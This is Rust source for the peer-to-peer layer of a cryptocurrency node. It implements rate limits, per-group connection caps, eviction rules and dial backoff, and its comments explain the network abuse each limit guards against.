//! Peer-to-peer layer.
//!
//! Plain TCP, `std::net`, one thread per peer. No networking library: in code
//! that receives bytes from strangers, every dependency is an attack surface
//! nobody has reviewed.
//!
//! # The threading model, and why it cannot deadlock
//!
//! One thread accepts incoming connections, one thread reads each peer. The
//! shared state — chain, mempool, peer table — lives behind a single lock.
//!
//! The rule that prevents deadlock fits in one sentence: **we never hold the
//! lock during a network write.** Each handler computes, under the lock, the
//! list of replies to send, releases it, then sends. A slow peer therefore
//! cannot freeze the whole node by ceasing to read.
//!
//! # What compact relay does here
//!
//! When a block is accepted, we do not send five megabytes to every peer: we
//! announce the compact block, a few kilobytes, and the peer only asks again
//! for what it is missing. This is what reduces propagation latency, hence the
//! orphan rate, hence the superlinear advantage of large miners.

use crate::addr::AddrBook;
use crate::address::Network;
use crate::block::Block;
use crate::chain::{Accept, Chain};
use crate::compact::{CompactBlock, Reconstruction};
use crate::consensus::{NETWORK_MAGIC_MAINNET, NETWORK_MAGIC_TESTNET};
use crate::hash::Hash256;
use crate::mempool::Mempool;
use crate::outbox::{Outbox, Push};
use crate::tx::Transaction;
use crate::wire::{
    InvItem, InvKind, Message, WireError, HEADER_LEN, MAX_PAYLOAD, MIN_PROTOCOL_VERSION,
    PROTOCOL_VERSION,
};
use std::collections::{HashMap, HashSet, VecDeque};
use std::io::Read;
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

/// Ban score beyond which we disconnect.
pub const BAN_THRESHOLD: u32 = 100;

/// Cost of an unreadable frame: a peer that sends ten is disconnected.
pub const MISCONDUCT_MALFORMED: u32 = 10;
/// Cost of an invalid block: far more serious, it is wasted work.
pub const MISCONDUCT_BAD_BLOCK: u32 = 50;

/// Maximum number of simultaneous peers.
pub const MAX_PEERS: usize = 32;

/// Slots that listening always leaves free for our outbound connections.
///
/// Without this reserve, a flood of inbound connections filled the
/// `MAX_PEERS` slots and the node could no longer dial anyone from its
/// address book — the anti-eclipse address book was then never consulted.
pub const RESERVED_OUTBOUND_SLOTS: usize = 8;

/// Compact block reconstructions that a peer can leave pending.
///
/// Without a bound, a peer announced incomplete compact blocks one after
/// another and never answered the request for the missing transactions: each
/// announcement stayed in memory, with no limit and no deadline. One
/// reconstruction in flight per peer is what the protocol calls for; four
/// leave room for two blocks found back to back.
pub const MAX_PENDING_RECONSTRUCTIONS: usize = 4;

/// Time granted to a peer to deliver a block body we asked it for.
///
/// # The defect this closes
///
/// Missing bodies were requested from the peer that had announced the
/// headers, and nothing watched for the reply: a peer that answered pings but
/// withheld the bodies froze the synchronization forever. Past this timeout,
/// the request is made again to another peer and the withholder loses points;
/// a node bootstrapped from a single malicious address at least ends up
/// disconnecting it.
pub const BODY_TIMEOUT: Duration = Duration::from_secs(60);

/// Cost of a body requested and never delivered. Two are enough to disconnect.
pub const MISCONDUCT_BODY_WITHHELD: u32 = 50;

/// Maintenance rounds in a row in which a peer let a body go overdue without
/// delivering a single one, on time or late, before it is charged with
/// withholding even though it answers our transaction requests. See
/// `Peer::body_overdue_rounds`.
pub const MAX_BODY_OVERDUE_ROUNDS: u8 = 3;

/// Block bodies we accept having requested from one peer without having
/// received them yet.
///
/// # The defect this closes
///
/// The table of requested bodies had no cap: its only purge was time-based,
/// at [`BODY_TIMEOUT`]. Yet the headers that cause a body to be requested are
/// checked only for **chaining**, not for work — checking the work of two
/// thousand headers would cost more than what it protects, since Q21's proof
/// is memory-hard. Fabricating offline a sequence of headers perfectly chained
/// onto our tip therefore costs nothing, and each batch of two thousand caused
/// two thousand more tokens to be recorded, without bound, for the minute the
/// delivery timeout lasts.
///
/// The safety bound of header-based synchronization is therefore this cap,
/// not a work check: whatever a peer announces, it never makes us request
/// more than sixteen bodies at a time. The rest waits in a queue, itself
/// bounded ([`MAX_PENDING_BODIES`]), and is only requested as bodies arrive.
/// Sixteen are enough to keep a link busy: a requested body never waits for
/// the next one to go out.
pub const MAX_BODIES_IN_FLIGHT: usize = 16;

/// Bodies remembered per peer as asked from it and not yet received from it
/// (`Peer::late_bodies`): its sixteen in flight, and as many that another
/// peer brought first and that it may still be sending.
pub const LATE_BODIES_MAX: usize = 2 * MAX_BODIES_IN_FLIGHT;

/// How long a late body keeps its in-flight slot, counted from the moment
/// it went late: sixteen body transits, 48 minutes. A peer delivering at
/// least one body per transit ([`body_transit_max`]) still owes us at most
/// sixteen, and the last of them arrives within that time: a link of
/// 16 KiB a second sends sixteen full blocks in half an hour. A body that
/// takes longer frees its slot, so that no peer pins a slot for ever by
/// delivering just enough.
fn late_hold() -> Duration {
    body_transit_max() * MAX_BODIES_IN_FLIGHT as u32
}

/// Whether a late body, gone late `at`, still holds its slot at `now`.
fn late_holds(at: Instant, now: Instant) -> bool {
    now.saturating_duration_since(at) < late_hold()
}

/// Remembers `h`, asked from a peer and late from `now`, among its late
/// bodies: past [`LATE_BODIES_MAX`], a body we already have is forgotten
/// first, so that one still to come is recognized when it arrives.
fn remember_late(late: &mut VecDeque<(Hash256, Instant)>, h: Hash256, chain: &Chain, now: Instant) {
    if late.iter().any(|(l, _)| *l == h) {
        return;
    }
    if late.len() >= LATE_BODIES_MAX {
        match late.iter().position(|(l, _)| chain.has_block(l)) {
            Some(i) => {
                late.remove(i);
            }
            None => {
                late.pop_front();
            }
        }
    }
    late.push_back((h, now));
}

/// Bodies asked from a second peer after a first one answered with a body that
/// is not the one of its header, remembered at once. See
/// [`Node::ask_another_for`].
const MAX_ASKED_AGAIN: usize = 32;

/// How long a node says it is up to date as usual although few others confirm
/// it: time enough for the calls of a start, and for a lost connection to be
/// replaced. See [`Node::few_sources`].
pub const FEW_SOURCES_AFTER: Duration = Duration::from_secs(600);

/// Block bodies a peer can leave us to request, while waiting for an
/// in-flight slot to free up.
///
/// A batch of headers contains at most [`crate::wire::MAX_HEADERS`]; a peer's
/// queue is replaced at each batch, and therefore never exceeds one batch.
/// These are identifiers, not headers: sixty-four kibibytes at most per peer.
pub const MAX_PENDING_BODIES: usize = crate::wire::MAX_HEADERS;

/// Unsolicited compact block announcements a peer can push right away.
///
/// An honest peer only announces what it has just accepted: a few blocks per
/// minute at most, and the bodies that **we** requested from it are not
/// counted here. Eight let through two blocks found back to back and a small
/// reorg.
pub const CMPCT_BUCKET_MAX: u64 = 8;

/// Sustained rate of unsolicited compact announcements granted to a peer, per
/// second.
///
/// # The defect this closes
///
/// A compact announcement whose parent is known triggered, **under the global
/// lock**, a scan of the mempool with one SipHash per transaction and an
/// allocation of the announced size — up to sixty-five thousand slots —
/// before the slightest check rejected it. `tx` and the snapshot had a
/// bucket; compact announcements did not, and nothing penalized a peer that
/// pushed two hundred in a row. One block per second at a sustained rate is
/// still sixty times the network's cadence.
pub const CMPCT_RATE_PER_SEC: u64 = 1;

/// Cost of a rejected compact announcement: beyond the bucket, or rejected by
/// the reconstruction itself (missing coinbase, index outside the block,
/// absurd number of transactions — shapes only the sender could have
/// produced). Ten are enough to disconnect, as for unreadable frames.
pub const MISCONDUCT_CMPCT_REJECTED: u32 = 10;

/// Inbound connections admitted from the same network group (/16 in IPv4,
/// /64 in IPv6 — see [`inbound_group`]).
///
/// A single address could occupy all thirty-two slots; four per group let a
/// machine or a small network come in several times, without a single range
/// being able to shut the door on the others.
pub const INBOUND_PER_GROUP: usize = 4;

/// Network group of an inbound connection, for slot diversity.
///
/// Two families, two granularities: in IPv4 the address book's `/16`, in IPv6
/// the `/64` — that is the prefix a hosting provider gives to a single
/// machine, hence the unit below which distinct addresses cost nothing.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum NetGroup {
    V4([u8; 2]),
    V6([u8; 8]),
}

/// Group of an inbound address, or `None` if it has none.
///
/// # The defect this closes
///
/// Group diversity was computed only for IPv4 addresses: every IPv6
/// connection fell into the "no group" case and escaped
/// [`INBOUND_PER_GROUP`]. A single `/64` — the allocation of any rented
/// server — could then occupy every inbound slot, as long as the node
/// listened on IPv6. The `/64` is the answer: it is the accepted equivalent
/// of the v4 `/16`.
///
/// An IPv4 address presented in its IPv6 form (`::ffff:a.b.c.d`, which is
/// what listening on `[::]` yields) is grouped with the IPv4 ones: treating
/// it as a `/64` would put the entire v4 Internet in a single group.
///
/// The key under which the onion book counts the names one source wrote
/// (see [`crate::addr::ONION_SHARE_PER_SOURCE`]): the peer's address group,
/// every Tor peer being one. Never [`crate::addr::ONION_SOURCE_LOCAL`].
///
/// Written to `onions.dat`, so computed the same way by every build: a
/// SipHash with fixed keys over fixed bytes, not the standard library's
/// hasher, whose algorithm may change from one Rust release to the next.
fn onion_source(source: (Option<NetGroup>, bool)) -> u64 {
    let mut b = Vec::with_capacity(10);
    match source.0 {
        None => b.push(0),
        Some(NetGroup::V4(g)) => {
            b.push(4);
            b.extend_from_slice(&g);
        }
        Some(NetGroup::V6(g)) => {
            b.push(6);
            b.extend_from_slice(&g);
        }
    }
    b.push(u8::from(source.1));
    source_key(b"group", &b)
}

/// The source key of a peer reached at an onion name: its stand-in itself.
fn onion_source_of_label(a: SocketAddr) -> u64 {
    let mut b = match a.ip() {
        std::net::IpAddr::V4(ip) => ip.octets().to_vec(),
        std::net::IpAddr::V6(ip) => ip.octets().to_vec(),
    };
    b.extend_from_slice(&a.port().to_be_bytes());
    source_key(b"label", &b)
}

/// A source key, never [`crate::addr::ONION_SOURCE_LOCAL`] (zero).
fn source_key(domain: &[u8], data: &[u8]) -> u64 {
    let mut h = crate::siphash::SipHasher::new(0x5132_315f_6f6e_696f, 0x6e5f_736f_7572_6365);
    h.update(domain);
    h.update(&[0]);
    h.update(data);
    h.finalize().max(1)
}

/// The stand-in address of a peer dialed at an onion name (see
/// [`crate::socks::Target::label`]).
fn is_onion_label(a: SocketAddr) -> bool {
    crate::socks::Target::is_label(a)
}

/// Loopback is not a group: several nodes on the same machine (regtest,
/// tests) do not eclipse one another.
pub fn inbound_group(address: SocketAddr) -> Option<NetGroup> {
    match address {
        SocketAddr::V4(a) if !a.ip().is_loopback() => {
            Some(NetGroup::V4(crate::addr::group(a.ip().octets())))
        }
        SocketAddr::V4(_) => None,
        SocketAddr::V6(a) => match a.ip().to_ipv4_mapped() {
            Some(v4) if v4.is_loopback() => None,
            Some(v4) => Some(NetGroup::V4(crate::addr::group(v4.octets()))),
            None if a.ip().is_loopback() => None,
            None => {
                let o = a.ip().octets();
                let mut prefix = [0u8; 8];
                prefix.copy_from_slice(&o[..8]);
                Some(NetGroup::V6(prefix))
            }
        },
    }
}

/// Is this address the machine itself?
///
/// What a Tor onion service delivers: every connection through it arrives
/// from loopback, whoever is behind it.
fn is_loopback(address: SocketAddr) -> bool {
    match address {
        SocketAddr::V4(a) => a.ip().is_loopback(),
        SocketAddr::V6(a) => match a.ip().to_ipv4_mapped() {
            Some(v4) => v4.is_loopback(),
            None => a.ip().is_loopback(),
        },
    }
}

/// Inbound connections from loopback a public node keeps at most: half of
/// the inbound slots.
///
/// # The defect this closes
///
/// Loopback is not an address group (see [`inbound_group`]), so
/// [`INBOUND_PER_GROUP`] never applied to it. On a node with an onion
/// service, every connection through Tor arrives from loopback: anyone could
/// open twenty-four circuits and hold every inbound slot. Regtest keeps no
/// such bound: several nodes on one machine are its normal use.
pub const INBOUND_LOOPBACK_MAX: usize = (MAX_PEERS - RESERVED_OUTBOUND_SLOTS) / 2;

/// Inbound peers kept out of reach of eviction for having delivered, most
/// recently, something we asked for.
pub const EVICTION_PROTECT_DELIVERING: usize = 4;

/// Inbound peers kept out of reach of eviction for having been connected
/// longest, once [`EVICTION_PROTECT_DELIVERING`] are set aside.
pub const EVICTION_PROTECT_OLDEST: usize = 8;

/// At most this many protected seats per address group
/// ([`EVICTION_PROTECT_PER_GROUP_TOR`] for the loopback, where every Tor
/// peer arrives): protection goes to diverse groups.
pub const EVICTION_PROTECT_PER_GROUP: usize = 2;
pub const EVICTION_PROTECT_PER_GROUP_TOR: usize = 6;

/// What becomes of an inbound connection.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum InboundDecision {
    /// There is room.
    Admit,
    /// There is room once this inbound peer is gone.
    Evict(u64),
    /// No room, and none to make; the reason goes to the log.
    Refuse(&'static str),
}

/// Frames a peer may send once its handshake is done, at once, then per
/// second: a node catching up receives a few hundred a second at most.
pub const FRAME_BURST: u32 = 2_000;
pub const FRAMES_PER_SECOND: u32 = 1_000;
/// Frames a connection may send before its handshake is done: a version, a
/// verack, and little else. A peer that reconnected after each burst got a
/// fresh one every time, before saying who it was (red-team campaign 7).
pub const FRAMES_BEFORE_HANDSHAKE: u32 = 16;

/// The frame budget of one connection, kept by its own read loop.
struct FrameBudget {
    tokens: u32,
    last: Instant,
    open: bool,
}

impl FrameBudget {
    fn new(now: Instant) -> FrameBudget {
        FrameBudget {
            tokens: FRAMES_BEFORE_HANDSHAKE,
            last: now,
            open: false,
        }
    }

    /// One frame, if the budget allows it; `handshaked` is asked only when
    /// the budget before the handshake runs out.
    fn take(&mut self, now: Instant, handshaked: impl FnOnce() -> bool) -> bool {
        if self.open {
            let gain = now.saturating_duration_since(self.last).as_millis() as u64
                * u64::from(FRAMES_PER_SECOND)
                / 1000;
            if gain > 0 {
                self.tokens = (u64::from(self.tokens) + gain).min(u64::from(FRAME_BURST)) as u32;
                self.last = now;
            }
        } else if self.tokens == 0 && handshaked() {
            self.open = true;
            self.tokens = FRAME_BURST;
            self.last = now;
        }
        if self.tokens == 0 {
            return false;
        }
        self.tokens -= 1;
        true
    }
}

/// Inbound connections an address group may open per
/// [`INBOUND_ARRIVALS_WINDOW`], admitted or not.
pub const INBOUND_ARRIVALS_PER_GROUP: usize = 6;
pub const INBOUND_ARRIVALS_WINDOW: Duration = Duration::from_secs(60);

/// The reason an entry point gives, in a `reject` for the command `version`,
/// just before it closes an inbound connection it has no room for: its
/// address group has all its [`INBOUND_PER_GROUP`] slots. The refused node
/// can then say why, where it saw only a closed connection: the fifth node of
/// a household waited forever, and nothing told its holder (testnet, 0.6.2).
///
/// Every node since 0.4.0 reads a `reject` and ignores it, before the
/// handshake as after it: nothing changes in the protocol, the protection
/// stays the same, and an older node simply learns nothing.
pub const REFUSED_GROUP_FULL: &str = "group-full";
/// Its address group arrived too often: see [`INBOUND_ARRIVALS_PER_GROUP`].
pub const REFUSED_GROUP_ARRIVALS: &str = "group-arrivals";
/// No inbound slot is free, and none could be made.
pub const REFUSED_FULL: &str = "full";
/// How long the refusal an entry point explained is remembered, for the
/// status.
pub const REFUSAL_MEMORY: Duration = Duration::from_secs(600);
/// Entry points kept as such ([`Node::note_entry_point`]): far more than
/// the addresses a bootstrap list resolves to.
pub const MAX_ENTRY_POINTS: usize = 256;

/// The wait before an entry point whose link just failed is dialed again,
/// doubled at each failure in a row up to [`DIAL_BACKOFF_MAX`], plus a random
/// quarter of it.
///
/// # The defect this closes
///
/// Every link to an entry point that failed or ended was dialed again at the
/// next round of the node's loop, fifteen seconds later, for ever; and each
/// call is an arrival for the caller's whole household at the entry point
/// ([`INBOUND_ARRIVALS_PER_GROUP`], six a minute, counted before anything
/// else). In the 30-hour load test of 0.6.4 the entry points, slowed down,
/// did not finish handshakes within thirty seconds; the home nodes gave up
/// and called again, and their calls alone kept the household refused at
/// both entry points for two hours. Eight nodes of a household, all failing,
/// now call about twice a minute at most once the wait reaches its cap, where
/// they called thirty-two times; the first retry still comes after fifteen
/// seconds, so an ordinary cut costs nothing more. Nothing changes on the
/// entry point's side.
///
/// A link fails when its connection could not be opened, when it ended
/// before its handshake, or within [`ENTRY_LINK_STABLE`] of its opening; one
/// that lasted longer clears the wait. Only entry points
/// ([`Node::note_entry_point`], or a bootstrap label configured for Tor) are
/// concerned: an address from gossip is tried as before.
pub const DIAL_BACKOFF_BASE: Duration = Duration::from_secs(15);
/// The longest wait of [`DIAL_BACKOFF_BASE`], before its random quarter.
pub const DIAL_BACKOFF_MAX: Duration = Duration::from_secs(240);
/// A link to an entry point that lasts this long was a success.
pub const ENTRY_LINK_STABLE: Duration = Duration::from_secs(120);
/// The longest wait before an address the operator configured for Tor is
/// dialed again ([`Node::set_configured_targets`]): the operator named it,
/// and through Tor its calls do not all come from the household's address.
pub const CONFIGURED_DIAL_WAIT_MAX: Duration = Duration::from_secs(60);
/// The least wait after an entry point refused us for
/// [`REFUSED_GROUP_ARRIVALS`] (it takes the household again a minute later),
/// plus up to [`REFUSED_ARRIVALS_JITTER`].
pub const REFUSED_ARRIVALS_WAIT: Duration = Duration::from_secs(60);
pub const REFUSED_ARRIVALS_JITTER: Duration = Duration::from_secs(30);
/// The least wait after an entry point refused us for [`REFUSED_GROUP_FULL`]
/// (a seat frees only when a node of the household leaves), plus up to
/// [`REFUSED_FULL_JITTER`].
pub const REFUSED_FULL_WAIT: Duration = Duration::from_secs(300);
pub const REFUSED_FULL_JITTER: Duration = Duration::from_secs(60);

/// The error of a dial postponed by [`DIAL_BACKOFF_BASE`]: no socket was
/// opened.
pub const DIAL_POSTPONED: &str = "dial postponed: this entry point failed a moment ago";

/// A random number for the jitter of the dial waits; zero if the system has
/// none to give, which only removes the jitter.
fn jitter_seed() -> u64 {
    crate::rng::bytes::<8>().map_or(0, u64::from_le_bytes)
}

/// `random` modulo `span`, plus one millisecond of room: a jitter of zero to
/// `span`.
fn jitter(span: Duration, random: u64) -> Duration {
    Duration::from_millis(random % (span.as_millis() as u64 + 1))
}

/// The wait after `failures` failed links in a row (at least one).
fn dial_wait(failures: u8, random: u64) -> Duration {
    let shift = u32::from(failures.max(1) - 1).min(16);
    let wait = DIAL_BACKOFF_BASE
        .saturating_mul(1u32 << shift)
        .min(DIAL_BACKOFF_MAX);
    wait + jitter(wait / 4, random)
}

/// The least wait an entry point's refusal asks for.
fn refusal_wait(code: &str, random: u64) -> Duration {
    match refusal_code(code) {
        Some(REFUSED_GROUP_ARRIVALS) => {
            REFUSED_ARRIVALS_WAIT + jitter(REFUSED_ARRIVALS_JITTER, random)
        }
        Some(REFUSED_GROUP_FULL) => REFUSED_FULL_WAIT + jitter(REFUSED_FULL_JITTER, random),
        _ => Duration::ZERO,
    }
}

/// Where the redial of one entry point stands. See [`DIAL_BACKOFF_BASE`].
#[derive(Debug, Clone, Copy)]
struct DialBackoff {
    /// Failed links in a row.
    failures: u8,
    /// No dial before this.
    not_before: Instant,
    /// The last dial asked was postponed, not failed: see
    /// [`Node::note_connect_failure`].
    postponed: bool,
}

/// The log reason of a refusal for a group that has all its slots.
const GROUP_SLOTS_TAKEN: &str = "its address group already has all its slots";

/// A refusal code this version knows, as its constant; `None` otherwise.
fn refusal_code(reason: &str) -> Option<&'static str> {
    match reason {
        REFUSED_GROUP_FULL => Some(REFUSED_GROUP_FULL),
        REFUSED_GROUP_ARRIVALS => Some(REFUSED_GROUP_ARRIVALS),
        REFUSED_FULL => Some(REFUSED_FULL),
        _ => None,
    }
}

/// What a refusal code means, for the log and `q21 diagnostic`; `None` for a
/// code this version does not know.
pub fn refusal_explanation(code: &str) -> Option<String> {
    match refusal_code(code)? {
        REFUSED_GROUP_FULL => Some(format!(
            "too many nodes from your network are already connected to it (at most \
             {INBOUND_PER_GROUP} per home connection)"
        )),
        REFUSED_GROUP_ARRIVALS => Some(
            "too many connections from your network within the last minute: it takes them \
             again a minute later"
                .to_string(),
        ),
        _ => Some("it has no free slot for a new connection".to_string()),
    }
}

/// How long a refused connection is kept open, reading what the caller
/// sends, after its `reject` frame ([`send_refusal`]).
pub const REFUSAL_LINGER: Duration = Duration::from_secs(3);

/// Refused connections kept open at once to read what their callers send
/// ([`send_refusal`]); past it, a refused connection is closed at once.
pub const MAX_LINGERING_REFUSALS: usize = 32;

/// The bytes read at most from one refused caller ([`send_refusal`]).
const REFUSAL_DRAIN_MAX: usize = 64 * 1024;

/// Refused connections being read until their caller hangs up.
static LINGERING_REFUSALS: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

/// Tells a refused caller why, in one `reject` frame, then closes. Never
/// waits: a few dozen bytes on a fresh socket, written once without blocking,
/// and lost if they do not fit — a caller that reads nothing does not hold
/// the accept loop.
///
/// # Why the connection is not closed at once
///
/// A socket closed while its caller still sends is answered with a reset,
/// and Windows throws away what the caller had received but not yet read
/// when that reset arrives: a caller whose `version` reached us just after
/// the close never read the frame telling it why, and said nothing of the
/// refusal (a test of 0.6.4 failed so on the Windows runner of the
/// continuous integration). The connection is therefore read on its own
/// thread, up to [`REFUSAL_DRAIN_MAX`] bytes, until the caller hangs up or
/// [`REFUSAL_LINGER`] has passed; at most [`MAX_LINGERING_REFUSALS`] at once,
/// beyond which it is closed at once, as before.
fn send_refusal(stream: TcpStream, magic: [u8; 4], code: &str) {
    use std::io::Write;
    let frame = Message::Reject {
        command: "version".to_string(),
        reason: code.to_string(),
    }
    .frame(magic);
    if stream.set_nonblocking(true).is_err() {
        return;
    }
    let _ = (&stream).write(&frame);
    let _ = stream.shutdown(std::net::Shutdown::Write);
    let mut sink = [0u8; 1024];
    let _ = (&stream).read(&mut sink);
    let taken = LINGERING_REFUSALS.fetch_update(Ordering::AcqRel, Ordering::Acquire, |n| {
        (n < MAX_LINGERING_REFUSALS).then_some(n + 1)
    });
    if taken.is_err() {
        return;
    }
    let spawned = std::thread::Builder::new()
        .name("q21-refusal".into())
        .spawn(move || {
            drain_refused(stream);
            LINGERING_REFUSALS.fetch_sub(1, Ordering::AcqRel);
        });
    if spawned.is_err() {
        LINGERING_REFUSALS.fetch_sub(1, Ordering::AcqRel);
    }
}

/// Reads a refused connection until its caller hangs up, [`REFUSAL_LINGER`]
/// has passed or [`REFUSAL_DRAIN_MAX`] bytes have come, then closes it.
fn drain_refused(stream: TcpStream) {
    if stream.set_nonblocking(false).is_err() {
        return;
    }
    let start = Instant::now();
    let mut sink = [0u8; 1024];
    let mut read = 0usize;
    while read < REFUSAL_DRAIN_MAX {
        let left = match REFUSAL_LINGER.checked_sub(start.elapsed()) {
            Some(left) if !left.is_zero() => left,
            _ => break,
        };
        if stream.set_read_timeout(Some(left)).is_err() {
            break;
        }
        match (&stream).read(&mut sink) {
            Ok(0) | Err(_) => break,
            Ok(n) => read += n,
        }
    }
}

/// A group whose callers hung up this many times within their first minute,
/// within [`INBOUND_REDIAL_WINDOW`], redials: its seats lose the newcomer's
/// first-minute grace. A seat kept young by hanging up and calling again
/// within the minute, one seat per address group, still locked an entry
/// point against every newcomer (red-team campaign 8, round 2). Only the
/// caller's own hang-ups count: an honest wallet this node let go, and that
/// calls again, keeps its grace (third round: counting arrivals took it from
/// a wallet evicted twice).
pub const INBOUND_REDIALS: usize = 2;
pub const INBOUND_REDIAL_WINDOW: Duration = Duration::from_secs(600);

/// How long having delivered something protects a peer from eviction: an
/// occupant that relayed one transaction once was protected for good, and
/// four of them locked the onion pool (red-team campaign 7).
pub const EVICTION_DELIVERING_FRESH: Duration = Duration::from_secs(600);

/// Inbound peers never protected, whatever the pool: there is always one
/// seat a newcomer can be given (red-team campaign 7).
pub const EVICTION_ALWAYS_OPEN: usize = 4;

/// A peer that completed its handshake this recently is not evicted: a
/// newcomer gets the time to sync before anyone can take its seat.
pub const EVICTION_NEWCOMER_GRACE: Duration = Duration::from_secs(60);

/// A connection still saying who it is, this recently, is not evicted: an
/// honest newcomer's handshake through Tor takes a second or two.
pub const EVICTION_HALF_OPEN_GRACE: Duration = Duration::from_secs(5);

/// The inbound peer to let go to make room for an arrival from `from`,
/// among those `eligible` selects.
///
/// # The defect this closes
///
/// A full node refused every newcomer: whoever filled the inbound slots
/// first, from enough address groups, kept them, and honest newcomers found
/// the door shut for as long as the occupant liked. Now a full node makes
/// room, but never at the expense of the peers that matter most:
///
/// - the [`EVICTION_PROTECT_DELIVERING`] that were most recently first to
///   bring a block we took or a transaction we admitted, within the last
///   [`EVICTION_DELIVERING_FRESH`] — work or fees an occupant cannot fake for
///   free, and cannot bank;
/// - then the [`EVICTION_PROTECT_OLDEST`] connected longest;
/// - never more than all but [`EVICTION_ALWAYS_OPEN`] of the candidates.
///
/// Among the rest: a connection that has not completed its handshake within
/// [`EVICTION_HALF_OPEN_GRACE`] goes first; then the most recent of the
/// arrival's own address group; then, from another group, the most recent
/// peer past its [`EVICTION_NEWCOMER_GRACE`] — or none, and the arrival is
/// refused. Until 0.5.8 the most recent connection went, whoever it was: an
/// occupant arriving again and again evicted every honest newcomer before it
/// could sync (red-team campaign 7). An occupant now replaces its own
/// connections, and to evict anyone else needs a new address group each
/// time, which then cannot touch a newcomer within its first minute.
fn eviction_candidate(
    peers: &HashMap<u64, Peer>,
    hangups: &HashMap<NetGroup, Vec<Instant>>,
    from: Option<SocketAddr>,
    eligible: impl Fn(&Peer) -> bool,
) -> Option<u64> {
    let now = Instant::now();
    let mut cands: Vec<(u64, &Peer)> = peers
        .iter()
        .filter(|(_, p)| !p.outbound && eligible(p))
        .map(|(id, p)| (*id, p))
        .collect();
    // Deterministic order: oldest first, then by id.
    cands.sort_by(|a, b| a.1.connected_at.cmp(&b.1.connected_at).then(a.0.cmp(&b.0)));
    // The address group of a peer: loopback (every arrival through Tor) is
    // one.
    let group = |a: SocketAddr| (inbound_group(a), is_loopback(a));
    // Protection goes to diverse groups: at most a few seats of one group
    // are protected, so a few address groups cannot hold every protected
    // seat (red-team campaign 8). Through Tor, every peer is of one group.
    let cap = |p: &Peer| {
        if is_loopback(p.addr) {
            EVICTION_PROTECT_PER_GROUP_TOR
        } else {
            EVICTION_PROTECT_PER_GROUP
        }
    };
    let mut protected: Vec<u64> = Vec::new();
    let mut per_group: HashMap<(Option<NetGroup>, bool), usize> = HashMap::new();
    let mut useful: Vec<(u64, Instant, &Peer)> = cands
        .iter()
        .filter(|(_, p)| p.handshaked)
        .filter_map(|(id, p)| p.last_useful.map(|t| (*id, t, *p)))
        .filter(|(_, t, _)| now.saturating_duration_since(*t) < EVICTION_DELIVERING_FRESH)
        .collect();
    useful.sort_by(|a, b| b.1.cmp(&a.1).then(a.0.cmp(&b.0)));
    for (id, _, p) in &useful {
        if protected.len() >= EVICTION_PROTECT_DELIVERING {
            break;
        }
        let n = per_group.entry(group(p.addr)).or_insert(0);
        if *n < cap(p) {
            *n += 1;
            protected.push(*id);
        }
    }
    let delivering = protected.len();
    for (id, p) in &cands {
        if protected.len() >= delivering + EVICTION_PROTECT_OLDEST {
            break;
        }
        if !p.handshaked || protected.contains(id) {
            continue;
        }
        let n = per_group.entry(group(p.addr)).or_insert(0);
        if *n < cap(p) {
            *n += 1;
            protected.push(*id);
        }
    }
    protected.truncate(cands.len().saturating_sub(EVICTION_ALWAYS_OPEN));
    let age = |p: &Peer| now.saturating_duration_since(p.connected_at);
    let rest: Vec<&(u64, &Peer)> = cands
        .iter()
        .filter(|(id, _)| !protected.contains(id))
        .collect();
    // A connection that never said who it is, in time: the one that had
    // longest to.
    if let Some((id, _)) = rest
        .iter()
        .find(|(_, p)| !p.handshaked && age(p) >= EVICTION_HALF_OPEN_GRACE)
    {
        return Some(*id);
    }
    // Past its first minute: a newcomer is never the one to go, whatever the
    // arrival — through Tor, every arrival is of the same group.
    // A seat of a group that keeps hanging up young has no grace: it stays
    // young only by calling again (red-team campaign 8).
    let redialing = |p: &Peer| {
        inbound_group(p.addr)
            .and_then(|gr| hangups.get(&gr))
            .is_some_and(|v| {
                v.iter()
                    .filter(|t| now.saturating_duration_since(**t) < INBOUND_REDIAL_WINDOW)
                    .count()
                    >= INBOUND_REDIALS
            })
    };
    let settled = |p: &Peer| p.handshaked && (age(p) >= EVICTION_NEWCOMER_GRACE || redialing(p));
    // The arrival's own group (loopback is one): it replaces its own.
    if let Some(f) = from {
        if let Some((id, _)) = rest
            .iter()
            .rev()
            .find(|(_, p)| group(p.addr) == group(f) && settled(p))
        {
            return Some(*id);
        }
    }
    if let Some((id, _)) = rest.iter().rev().find(|(_, p)| settled(p)) {
        return Some(*id);
    }
    // Every seat left is in its first minute. The grace protects a newcomer,
    // not a group holding several seats: a group that redials its seats
    // before their minute is up kept every one of them, and refused every
    // newcomer (red-team campaign 8). The group with the most seats, more
    // than the arrival's own, gives up its most recent one.
    let mut count: HashMap<(Option<NetGroup>, bool), usize> = HashMap::new();
    for (_, p) in &rest {
        *count.entry(group(p.addr)).or_insert(0) += 1;
    }
    let own = from.map_or(0, |f| count.get(&group(f)).copied().unwrap_or(0));
    let most = count.values().copied().max().unwrap_or(0);
    if most < 2 || most <= own + 1 {
        return None;
    }
    // Ties: the most recent seat among the groups with the most.
    rest.iter()
        .rev()
        .find(|(_, p)| p.handshaked && count.get(&group(p.addr)) == Some(&most))
        .map(|(id, _)| *id)
}

/// Tells the operator, at most every ten minutes, that blocks are refused
/// for forking beyond this node's finality: harmless from a stray peer, but
/// the one sign of a node bound to the wrong chain (see NETWORK.md, "A new
/// node's first hour").
/// Blocks refused because their time lies beyond our clock's tolerance, by
/// source (see [`clock_sign_source`]): when it was seen and by how many
/// seconds it was ahead. Two sources within the last hour, and the likeliest
/// explanation is our own clock.
static CLOCK_SIGNS: std::sync::Mutex<Vec<(u64, u64, u64)>> = std::sync::Mutex::new(Vec::new());

/// How long a sign of a slow clock is remembered.
const CLOCK_SIGN_TTL: u64 = 3600;

/// Who a sign of a slow clock is counted for, or `None` if it is no sign.
///
/// Only a peer this node chose to dial: two connections calling in were
/// enough to show any computer the banner, by sending a block dated ahead,
/// with no proof of work (red-team campaign 9). And by address group, every
/// onion name and every peer on this machine being one of its own: one
/// operator holding two addresses side by side is one sign.
fn clock_sign_source(peer: &Peer, id: u64) -> Option<u64> {
    dialed_source(peer, id)
}

/// Who `peer` is counted for among those that show a chain this program
/// refuses, or `None`: one this node chose to dial, by address group, that
/// speaks a later protocol. See [`crate::refused`].
